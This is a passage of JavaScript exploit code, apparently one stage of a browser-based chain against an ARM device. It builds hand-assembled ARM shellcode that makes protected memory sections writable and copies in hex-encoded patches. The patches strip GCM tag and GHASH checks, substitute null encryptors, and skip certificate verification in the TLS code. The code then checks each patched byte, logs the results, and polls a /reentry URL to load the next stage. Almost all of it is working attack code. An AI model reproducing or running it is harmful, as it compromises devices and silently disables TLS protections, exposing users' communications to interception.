            [((P5B+0x3fa)>>>0), hxb("40a7502352413c23b27805013c24109bf523513b3a9b04a2d4002352413c413cac403b3c7aac88b27805013c24109bed2410a502490623470933063109413109acb2780901310924109bef2410a50249072347083f310824038cac25ff0084240731082407847c8c2c84931d2347093307310933073109ac33063109ac88b2780901310924109be823470a23470933063109ac25ff0084470b33063109310b2c8c310a24078a86b2310b2c84470a780901310924109bd8310a930d330623330623ac25e10088b278080131082580009b8423470941310933073109acb2780901310924109bef780410a229ff1f")], // crypto-method:GHASH-body-stripped@0x526a code 0x526a
            [((P5B+0x4e9)>>>0), hxb("3f2ad75f1f57ee001900000c0306")], // crypto-header:GHASH@0x5359(3arg/void,ml12,ms6) code 0x5359
            [((P5B+0x4f7)>>>0), hxb("0ea201ff")], // crypto-entry:GHASH-tramp@0x5367->0x526a code 0x5367
            [((P2B+0x912)>>>0), hxb("870ed75f1f5770001900000a0305")], // removeCipherSuite-header(CTR:3arg/void,ml10,ms5) code 0x2782
            [((P2B+0x920)>>>0), hxb("0e41a7502410a5025923523c3a9b04a25f003f40233304230403e606053a3c7c533d24109d0424105323543e3d9915413c3e7a413c3e7aac33043eac88b2780701a1e9240f4708403108ac25ff00842c7a47094031083109b231092500019b0a7808ff3108240c99df780510a29eff1f")], // crypto-method:CTR@0x2790 code 0x2790
            [((P5B+0xe97)>>>0), hxb("172dcf621f57dc014100021c0508")], // write-header(maxLocals28,maxStack8) code 0x5d07
            [((P5B+0xf89)>>>0), hxb("a2c8f6")], // write-trampoline->0x54c2(goto_w) code 0x5df9
            [((P5B+0x5ac)>>>0), hxb("3b24187a47193119a50249153309233315232408081a5234a6330e23331524083b081a5234a6331223331524083b7a2410081a5234a63309240b311924088e71b23309240c311971b267183309240824050105000467183315233119010500041f")], // write-handler-output-half@0x541c code 0x541c
            [((P5B+0x652)>>>0), hxb("3f631cde3024049108413a3309a22d093f631cde7c490b3f631cde78de10490c2410a502490d330c23330d232404081a5234a6330923330d24042408081a5234a6330d240f2402b23ba502490e413a330e233b081a5234a6330b330d330e070d90272410a50249162410a5024910330b3316233310230403e606052410a5024913330d23331323240c081a5234a63313240f2cb22410a5024914330b3313233314230403e606053b240f7a24048e4717241031177e24107a24107a47183118a5024911330923331123240d081a5234a6330e23331124103b081a5234a63311311824097c2468b23311311824037c3b24038a24108e71b23311311824027c3b24038a24088e71b2331131182c7c3b24038a71b22410a50249123310331133120712675323471a311a241099163312311a3312311aac3314311aac88b2781a01a1e6a218fe")], // write-handler-crypto-half@0x54c2 code 0x54c2
            [((P5B+0x2b2)>>>0), hxb("9b2dd75f1f573a01190000140308")], // readTag-header@0x5122(3arg/void,ml20,ms8) code 0x5122
            [((P5B+0x2c0)>>>0), hxb("0e40a7503a24187c513f631bde805a3f631bde78de1049062410a502490a2410a50249093305330a233309230403e606052410a502490d330623330d232404081a5234a64023330d24042408081a5234a6330d240f2cb22410a502490e3305330d23330e230403e606053b240f7a24048e4708241031087e24107a24107a543ea502490b3f63054708330b2404310824188e71b2330b2405310824108e71b2330b2406310824088e71b2330b2407310871b23f630823330b24082403081a5234a6330b240b3b24088e71b2330b240c3b71b2402408330b24103b081a5234a6330b3e24097c2468b2330b3e24037c3b24038a24108e71b2330b3e24027c3b24038a24088e71b2330b3e2c7c3b24038a71b22410a502490c3309330b330c0712675323533d24109912413d330c3dac330e3dac88b2780601a1eb1f")], // read-handler:readGcmTag_compact@0x5130-direct code 0x5130
            [((P5B+0x4fb)>>>0), hxb("40a7503a24187c513b9a04a2a2002410a50249143f4033140712305123471123471231122410991a311133143112ac403a24107c31127aac88864711781201a1e231119304a268003f631bde805a3f631bde78de1049062410a50249073306233307232404081a5234a64023330724042408081a5234a63307240f2402b23ba50249084024083308233b081a5234a6330533073308070d902733082340233b081a5234a63f3f63052c7a5f053b1824ff18")], // read-handler:readGcmOpen-body-stripped@0x536b code 0x536b
            [((P5B+0x640)>>>0), hxb("1e01d75f2357b200190000150308")], // readOpen-header@0x54b0(3arg/int,ml21,ms8) code 0x54b0
            [((P5B+0x64e)>>>0), hxb("0ea2abfe")], // readOpen-entry-tramp@0x54be->0x536b code 0x54be
            [((P5B+0xaff)>>>0), hxb("a28af7")], // read-trampoline->0x50fa(goto_w) code 0x596f
            [((P5B+0x28a)>>>0), hxb("3f631bde302404910c4533080104000250a26b083f33083f0712be54503a9a04a294093a54a23309")], // read-splice-test-cave@0x50fa code 0x50fa
            [((P5B+0x623)>>>0), hxb("3fa74f23503a39990f3f3aaf723894032c18780301a1ef2318")], // ccs-cave-reloc@0x5493 code 0x5493
            [((P5B+0x61f)>>>0), hxb("0ea20200")], // ccs-trampoline@0x548f->0x5493 code 0x548f
            [((P7B+0x266)>>>0), hxb("a24e03")], // keyex-trampoline->cave(goto_w) code 0x70d6
            [((P7B+0x5b5)>>>0), hxb("6d1b70003772262fc0ffff9406242fa2cefc3772262bc0ffff9406242fa2c0fca294fc")], // keyex-gcm-cave@0x7425(C02F/C02B->0x2f) code 0x7425
            [((P6B+0x537)>>>0), hxb("0e40de24932a40de7c5740de78cf41d5de11671ad5de10de11b9030fcfb90529cf4106057b5102671a06030915031bb90e46cf671a060e0663021b")], // generateEncryptor:GCM-safe(59B; MAClen==0->NullEncryptor) code 0x63a7
            [((P6B+0x4df)>>>0), hxb("de24960d")], // generateDecryptor:GCM-safe(MAClen==0->NullDecryptor) code 0x634f
            [((P8B+0xbc1)>>>0), hxb("9c")], // V12: TLSP_hash.getBytes(byte[],off,len) allow len==0 (ifle 9e -> iflt 9c) code 0x8a31
            [((P8B+0xc22)>>>0), hxb("9c")], // V12: TLSP_hash.xorBytes(byte[],off,len) allow len==0 (ifle 9e -> iflt 9c) code 0x8a92
            [((P8B+0x6fe)>>>0), hxb("4644de2403858802")], // V12c: idempotent restore of generateKeyMaterial client MAC PRF call @0x856e (in case stale)
            [((P8B+0x711)>>>0), hxb("4643de2403858802")], // V12c: idempotent restore of generateKeyMaterial server MAC PRF call @0x8581 (in case stale)
          ];
          for(var m2i=0;m2i<M2_SEGS.length;m2i++) SEGS.push(M2_SEGS[m2i]);
          // Build payload table + bytes at DBUF+0x14400 for kernel stub byte-copy loop
          var PT=((DBUF+0xE000)>>>0);
          var pb=[];
          function pb32(v){ v=v>>>0; pb.push(v&0xff,(v>>>8)&0xff,(v>>>16)&0xff,(v>>>24)&0xff); }
          var cur=12*(SEGS.length+1);
          for(var si=0;si<SEGS.length;si++){
            var sdest=SEGS[si][0]>>>0, sarr=SEGS[si][1], slen=sarr.length;
            pb32(sdest); pb32((PT+cur)>>>0); pb32(slen);
            // append payload later after table: store placeholder structure
            SEGS[si].push(cur); cur+=slen;
          }
          pb32(0); pb32(0); pb32(0);
          for(var si=0;si<SEGS.length;si++){
            var sarr=SEGS[si][1];
            for(var sj=0;sj<sarr.length;sj++){ pb.push(sarr[sj]&0xff); }
          }
          while(pb.length&7){ pb.push(0); }
          for(var po=0;po<pb.length;po+=8){
            var lo=((pb[po]|(pb[po+1]<<8)|(pb[po+2]<<16)|(pb[po+3]<<24))>>>0);
            var hi=((pb[po+4]|(pb[po+5]<<8)|(pb[po+6]<<16)|(pb[po+7]<<24))>>>0);
            writeDB((PT+po)>>>0,lo,hi);
          }
          var SECS=[@@D_P7@@,@@D_P6@@,@@D_SD@@,@@D_D1@@,@@D_CH@@,@@D_P8@@,@@D_P5@@,@@D_P2@@];
          var USEC=[];
          for(var si=0;si<SECS.length;si++){
            var seen=false;
            for(var sj=0;sj<USEC.length;sj++){ if(USEC[sj]===SECS[si]) seen=true; }
            if(!seen) USEC.push(SECS[si]);
          }
          function readDesc(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,5,0);
            scStr(6,11,outSlot);
          }
          for(var si=0;si<USEC.length;si++){ readDesc(USEC[si],0x80+si*8); }
          for(var si=0;si<USEC.length;si++){
            scLdr(6,11,0x80+si*8); scAndImm(7,6,3); scCmpImm(7,2); addAbortBranch(0x1A000000);
          }
          for(var si=0;si<USEC.length;si++){ setSectionWritable(USEC[si],0x80+si*8); }
          emitTlbFlush();
          function checkByte(addr,val){
            scReg(4,addr); scLdrb(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          function checkWord(addr,val){
            scReg(4,addr); scLdr(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          checkWord(P7B+0x134,0x0200b600);
          checkByte(SDA,0x1a);
          // Copy payload segments byte-by-byte from table at PT
          scReg(4,PT);
          var tloop=sc.length;
          scEmit(0xE4940004); // ldr r0,[r4],#4 dest
          scEmit(0xE4941004); // ldr r1,[r4],#4 src
          scEmit(0xE4942004); // ldr r2,[r4],#4 len
          scEmit(0xE3520000); // cmp r2,#0
          var beqDone=sc.length; scEmit(0x0A000000);
          var bloop=sc.length;
          scEmit(0xE4D13001); // ldrb r3,[r1],#1
          scEmit(0xE4C03001); // strb r3,[r0],#1
          scEmit(0xE2522001); // subs r2,r2,#1
          var bbne=sc.length; scEmit(0x1A000000);
          var bnext=sc.length; scEmit(0xEA000000);
          var doneCopy=sc.length;
          scBranch(beqDone,doneCopy,0x0A000000);
          scBranch(bbne,bloop,0x1A000000);
          scBranch(bnext,tloop,0xEA000000);
          // Clean dcache lines covering every destination segment
          scReg(4,PT);
          var ctbl=sc.length;
          scEmit(0xE4940004); // ldr r0,[r4],#4 dest
          scEmit(0xE4941004); // ldr r1,[r4],#4 src
          scEmit(0xE4942004); // ldr r2,[r4],#4 len
          scEmit(0xE3520000); // cmp r2,#0
          var beqCDone=sc.length; scEmit(0x0A000000);
          scEmit(0xE3C0501F); // bic r5,r0,#31
          scEmit(0xE0806002); // add r6,r0,r2
          var cline=sc.length;
          scEmit(0xEE075F3E); // mcr p15,0,r5,c7,c14,1 (clean dcache line)
          scEmit(0xE2855020); // add r5,r5,#32
          scEmit(0xE1550006); // cmp r5,r6
          var bclt=sc.length; scEmit(0xBA000000);
          var cnext=sc.length; scEmit(0xEA000000);
          var cdone=sc.length;
          scBranch(beqCDone,cdone,0x0A000000);
          scBranch(bclt,cline,0xBA000000);
          scBranch(cnext,ctbl,0xEA000000);
          scEmit(0xF57FF04F);
          scEmit(0xEE070F15);
          scEmit(0xF57FF04F);
          scEmit(0xF57FF06F);
          for(var si=0;si<USEC.length;si++){ restoreSection(USEC[si],0x80+si*8); }
          emitTlbFlush();
          checkByte(SDA+0x08,0x2f);
          checkByte(SDA+0x0b,0x00);
          checkByte(P5B+0x28a,0x3f); // read splice cave @0x50fa
          checkByte(P5B+0x2b2,0x9b); // readTag header @0x5122
          checkByte(P5B+0x2c0,0x0e); // readTag direct entry @0x5130
          checkByte(P5B+0x3fa,0x40); // GHASH stripped body @0x526a
          checkByte(P5B+0x4e9,0x3f); // GHASH header @0x5359
          checkByte(P5B+0x4f7,0x0e); // GHASH entry trampoline @0x5367
          checkByte(P5B+0x4fb,0x40); // readOpen stripped body @0x536b
          checkByte(P5B+0x5ac,0x3b); // write output half @0x541c
          checkByte(P5B+0x61f,0x0e); // checkCipherSuite tramp @0x548f
          checkByte(P5B+0x623,0x3f); // ccs cave @0x5493
          checkByte(P5B+0x640,0x1e); // readOpen header @0x54b0
          checkByte(P5B+0x64e,0x0e); // readOpen entry trampoline @0x54be
          checkByte(P5B+0x652,0x3f); // write crypto half @0x54c2
          checkByte(P5B+0xaff,0xa2); // read trampoline @0x596f
          checkByte(P5B+0xf89,0xa2); // write trampoline @0x5df9
          checkByte(P2B+0x891,0x40); // connstate write cave @0x2701
          checkByte(P2B+0x8ce,0x40); // connstate read cave @0x273e
          checkByte(P2B+0x57f,0xa2); // connstate write tramp @0x23ef
          checkByte(P2B+0x912,0x87); // CTR header @0x2782
          checkByte(CHB+0x703,0xcd); // verifyCert caller skip @0x3573
          checkByte(P7B+0x266,0xa2); // keyex trampoline @0x70d6
          checkByte(P7B+0x5b5,0x6d); // keyex cave @0x7425
          checkByte(P8B+0xbc1,0x9c); // V12 TLSP_hash.getBytes len==0 allowed @0x8a31
          checkByte(P8B+0xc22,0x9c); // V12 TLSP_hash.xorBytes len==0 allowed @0x8a92
          scReg(0,0x600d0001); scStr(0,11,0x70);
          var bDone=sc.length; scEmit(0xEA000000);
          var abortLbl=sc.length;
          scReg(0,0xdeadbeef); scStr(0,11,0x70);
          var endLbl=sc.length;
          scBranch(bDone,endLbl,0xEA000000);
          for(var ai=0;ai<aborts.length;ai++){
            scBranch(aborts[ai][0],abortLbl,aborts[ai][1]);
          }
          scReg(0,0x5343414e); scStr(0,11,0);
          scMovs(0,0); scEmit(0xE8BD8FF0);
          if(sc.length&1) scEmit(0xE1A00000);
          if(sc.length>1000){ throw new Error("S292 stub too big instructions="+sc.length+" bytes="+(sc.length*4)); }
          for(var wi=0; wi<sc.length; wi+=2){ writeDB((STUB+wi*4)>>>0,sc[wi],sc[wi+1]); }
          log("S292_STUB instructions="+sc.length+" bytes="+(sc.length*4));

          function putStr(T,s){
            for(var pi=0;pi<s.length+1;pi+=8){
              var lo=0, hi=0;
              for(var pj=0;pj<4;pj++){ var c=(pi+pj<s.length)?s.charCodeAt(pi+pj):0; lo=(lo|(c<<(pj*8)))>>>0; }
              for(var pj=0;pj<4;pj++){ var c=(pi+4+pj<s.length)?s.charCodeAt(pi+4+pj):0; hi=(hi|(c<<(pj*8)))>>>0; }
              writeDB((T+pi)>>>0,lo,hi);
            }
          }
          putStr(STR+0x00,"/dev/null");
          var wM=writeQ((D_addr+0x08)>>>0,0x10,0);
          var wD=writeQ(D_addr,V,structD);
          var wF=writeQ((C_addr+0x08)>>>0,SHELL,0);
          var wV=writeQ(C_addr,V2,structC);
          log("S292_WR shellN="+wsN+" M="+wM+" D="+wD+" F="+wF+" V="+wV+" STUB=0x"+STUB.toString(16));
          B[15000]=(DBUF*MIN);
          log("S292_READY");
          var dzz=D.zzz;
          var czz=C.zzz;
          log("S292_M1M2_DONE d="+String(dzz)+" c="+String(czz));
          var RESIDX=((RES-DBUF-0x18)>>>0)>>>3;
          function sbits(x){ if(typeof x!=="number") return [0,0]; if(!isFinite(x)) return [0,0]; if(x!==x) return [0,0]; return bitsOf(x); }
          var st=[];
          for(var si=0;si<23;si++){ var bb=sbits(C[RESIDX+si]); st.push(bb[0]); }
          function safeBytes(offaddr,nbytes){
            var out=[]; var baseIdx=((offaddr-DBUF-0x18)>>>0)>>>3;
            for(var wi=0;wi*4<nbytes;wi++){
              var bb2=sbits(C[baseIdx+wi]); var lo=bb2[0];
              out.push(lo&0xff,(lo>>>8)&0xff,(lo>>>16)&0xff,(lo>>>24)&0xff);
            }
            return out.slice(0,nbytes);
          }
          function wordsOf(offaddr,nwords){
            var by=safeBytes(offaddr,nwords*4); var arr=[];
            for(var wi=0;wi<nwords;wi++){ var w=((by[wi*4]|(by[wi*4+1]<<8)|(by[wi*4+2]<<16)|(by[wi*4+3]<<24))>>>0); arr.push(hx8(w)); }
            return arr;
          }
          log("S292_ENTER ret="+hx8(st[0])+" words="+wordsOf((DBUF+0x9800)>>>0,8).join(","));
          log("S292_START ret="+hx8(st[1]));
          log("S292_ALLOC ret="+hx8(st[2])+" memdesc="+wordsOf((DBUF+0x9900)>>>0,8).join(","));
          log("S292_ORIG m1="+hx8(st[4])+" m2="+hx8(st[6])+" v="+hx8(st[8]));
          log("S292_PATCH w="+hx8(st[9])+" rd="+hx8(st[10])+" v="+wordsOf((DBUF+0xa000)>>>0,1).join(","));
          log("S292_TRIG fd="+hx8(st[11])+" read="+hx8(st[12])+" close="+hx8(st[13]));
          var O=((DBUF+0x10000)>>>0);
          var OIDX=((O-DBUF-0x18)>>>0)>>>3;
          function getW(slot){ var bb=sbits(C[OIDX+slot]); return bb[0]>>>0; }
          log("S292_STATUS magic="+hx8(getW(0))+" st="+hx8(getW(0x70/8))+" base="+hx8(getW(8))+" self="+hx8(getW(9))+" dP8="+hx8(getW(0x50/8))+" dD1="+hx8(getW(0x58/8))+" dD6="+hx8(getW(0x60/8)));
          log("S292_PATCH_DONE");
          log("S292_REST m1w="+hx8(st[16])+" m2w="+hx8(st[17])+" vw="+hx8(st[18])+" v="+wordsOf((DBUF+0xa300)>>>0,1).join(","));
          log("S292_REOPEN fd="+hx8(st[20])+" read="+hx8(st[21])+" close="+hx8(st[22]));
          STAGE_OK=true;
        } else { log("S292_BADPRE"); }
      } else { log("S292_BADOBJ"); }
    }
  }
} catch(e){ log("S292_EXC "+e); }
function armNext(){
  var my=STAGE_ID;
  function poll(){
    try{
      var x=new XMLHttpRequest();
      x.open("GET","/reentry?poll="+(new Date().getTime()),true);
      x.onreadystatechange=function(){
        if(x.readyState===4){
          if(x.status===200 && x.responseText.indexOf('STAGE_ID="'+my+'"')<0){
            try{ location.replace("/reentry?next="+(new Date().getTime())); }catch(e){ location.reload(); }
          } else { setTimeout(poll, 2500); }
        }
      };
      x.send(null);
    }catch(e){ setTimeout(poll, 3000); }
  }
  setTimeout(poll, 1200);
}
